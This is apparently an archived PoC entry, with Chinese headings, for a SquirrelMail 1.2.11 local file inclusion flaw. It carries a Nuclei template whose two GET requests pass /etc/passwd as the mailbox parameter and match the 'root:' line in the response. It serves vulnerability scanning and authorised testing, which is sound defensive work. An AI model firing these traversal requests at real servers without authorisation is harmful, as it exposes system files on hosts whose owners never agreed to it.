---
title: 'squirrelmail-lfi: SquirrelMail 1.2.11 - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: squirrelmail
product: SquirrelMail
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/squirrelmail/squirrelmail-lfi.yaml
biupoc_url: https://poc.biu.life/ti/-z9dy_-VdWxhBmwbf-zrS5A-iELtapZieQhSVcj2A-Rrzlz-2O7_wzJi_F_gQWbTUz5PI8wydypO5T4COS_yWEHP7U2p0uLugdxR22s
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/squirrelmail/squirrelmail-lfi.yaml
- https://www.exploit-db.com/exploits/22793
- https://s4e.io/tools/squirrelmail-local-file-inclusion
- https://www.tenable.com/plugins/nessus/21630
- https://www.exploit-db.com/exploits/22792
- https://nvd.nist.gov/vuln/detail/CVE-2006-2842
- https://hackmag.com/security/exploits-squirrelmail-228
- https://squirrelmail.org/security/
- https://lwn.net/Articles/186830/
---

# squirrelmail-lfi: SquirrelMail 1.2.11 - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/-z9dy_-VdWxhBmwbf-zrS5A-iELtapZieQhSVcj2A-Rrzlz-2O7_wzJi_F_gQWbTUz5PI8wydypO5T4COS_yWEHP7U2p0uLugdxR22s) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：SquirrelMail
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

SquirrelMail 1.2.11 is vulnerable to local file inclusion.

## PoC

```yaml
id: squirrelmail-lfi

info:
  name: SquirrelMail 1.2.11 - Local File Inclusion
  author: dhiyaneshDk
  severity: high
  description: SquirrelMail 1.2.11 is vulnerable to local file inclusion.
  reference:
    - https://www.exploit-db.com/exploits/22793
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-22,CWE-73
  metadata:
    max-request: 2
  tags: lfi,squirrelmail,edb,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/src/read_body.php?mailbox=/etc/passwd&passed_id=1&"
      - "{{BaseURL}}/src/download.php?absolute_dl=true&passed_id=1&passed_ent_id=1&mailbox=/etc/passwd"

    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: regex
        regex:
          - "root:[x*]:0:0"

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100fad6c5c7cd739b00639449d78d033e3767010595ae16c5e9d2dbe35b90dcbbec022100f8fabf6618feb74aa1b0d316ba14aa2e0f8906568fd3bc0028e7b2c1e490cedf:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_squirrelmail-lfi-squirrelmail-1-2-11-local-file-inclusion.yaml`](../../pocs/2025/2025_squirrelmail-lfi-squirrelmail-1-2-11-local-file-inclusion.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/squirrelmail/squirrelmail-lfi.yaml
- https://www.exploit-db.com/exploits/22793
- https://s4e.io/tools/squirrelmail-local-file-inclusion
- https://www.tenable.com/plugins/nessus/21630
- https://www.exploit-db.com/exploits/22792
- https://nvd.nist.gov/vuln/detail/CVE-2006-2842
- https://hackmag.com/security/exploits-squirrelmail-228
- https://squirrelmail.org/security/
- https://lwn.net/Articles/186830/
